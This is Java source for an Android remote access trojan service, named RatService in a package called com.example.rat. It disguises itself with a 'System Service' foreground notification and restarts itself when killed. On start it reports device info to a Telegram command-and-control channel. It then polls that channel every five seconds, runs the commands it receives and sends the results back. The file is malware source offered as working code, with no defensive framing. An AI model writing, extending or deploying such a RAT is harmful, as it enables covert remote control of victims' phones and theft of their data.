package com.example.rat;
import android.app.*;
import android.content.Intent;
import android.os.*;
import java.util.concurrent.*;
public class RatService extends Service {
    private ScheduledExecutorService scheduler;
    @Override
    public void onCreate() {
        super.onCreate();
        startForeground(1, buildNotification());
        scheduler = Executors.newSingleThreadScheduledExecutor();
        scheduler.execute(() -> TelegramC2.send("🟢 Онлайн: " + CommandHandler.deviceInfo()));
        scheduler.scheduleAtFixedRate(() -> {
            try {
                String cmd = TelegramC2.poll();
                if (cmd != null) {
                    String result = CommandHandler.execute(this, cmd.trim());
                    if (result != null && !result.isEmpty()) TelegramC2.send("[" + cmd + "]\n" + result);
                }
            } catch (Exception ignored) {}
        }, 3, 5, TimeUnit.SECONDS);
    }
    private Notification buildNotification() {
        String ch = "sys";
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel c = new NotificationChannel(ch, "System", NotificationManager.IMPORTANCE_LOW);
            getSystemService(NotificationManager.class).createNotificationChannel(c);
        }
        return new Notification.Builder(this, ch).setContentTitle("System Service")
                .setContentText("Running").setSmallIcon(android.R.drawable.ic_menu_info_details).build();
    }
    @Override
    public int onStartCommand(Intent intent, int flags, int startId) { return START_STICKY; }
    @Override
    public IBinder onBind(Intent intent) { return null; }
    @Override
    public void onDestroy() {
        if (scheduler != null) scheduler.shutdownNow();
        super.onDestroy();
    }
}
